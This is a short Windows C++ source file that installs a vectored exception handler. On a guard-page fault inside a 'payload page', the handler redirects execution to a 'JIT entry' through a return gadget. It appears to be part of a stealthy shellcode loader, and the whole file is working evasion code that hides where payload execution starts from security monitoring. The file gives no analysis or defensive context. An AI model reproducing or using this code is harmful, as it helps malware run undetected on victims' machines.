#include <Windows.h>
#include "veh-handler.h"

LPVOID g_PayloadPage = nullptr;
SIZE_T g_PayloadPageSize = 0;
LPVOID g_JitEntry = nullptr;
UINT64 g_RetGadget = 0;

LONG CALLBACK VehHandler(EXCEPTION_POINTERS* pExceptionInfo) {

    if (pExceptionInfo == nullptr ||
        pExceptionInfo->ExceptionRecord == nullptr ||
        pExceptionInfo->ContextRecord == nullptr ||
        pExceptionInfo->ExceptionRecord->NumberParameters < 2 ||
        g_PayloadPage == nullptr ||
        g_PayloadPageSize == 0 ||
        g_JitEntry == nullptr ||
        g_RetGadget == 0)
        return EXCEPTION_CONTINUE_SEARCH;

    if (pExceptionInfo->ExceptionRecord->ExceptionCode != STATUS_GUARD_PAGE_VIOLATION)
        return EXCEPTION_CONTINUE_SEARCH;

    ULONG_PTR faultAddr = static_cast<ULONG_PTR>(
        pExceptionInfo->ExceptionRecord->ExceptionInformation[1]);
    ULONG_PTR pageStart = (ULONG_PTR)g_PayloadPage;
    ULONG_PTR pageEnd = pageStart + g_PayloadPageSize;

    if (faultAddr < pageStart || faultAddr >= pageEnd)
        return EXCEPTION_CONTINUE_SEARCH;

    PCONTEXT ctx = pExceptionInfo->ContextRecord;

    ctx->Rsp -= 8;
    *(UINT64*)ctx->Rsp = (UINT64)g_JitEntry;
    ctx->Rip = g_RetGadget;

    return EXCEPTION_CONTINUE_EXECUTION;
}
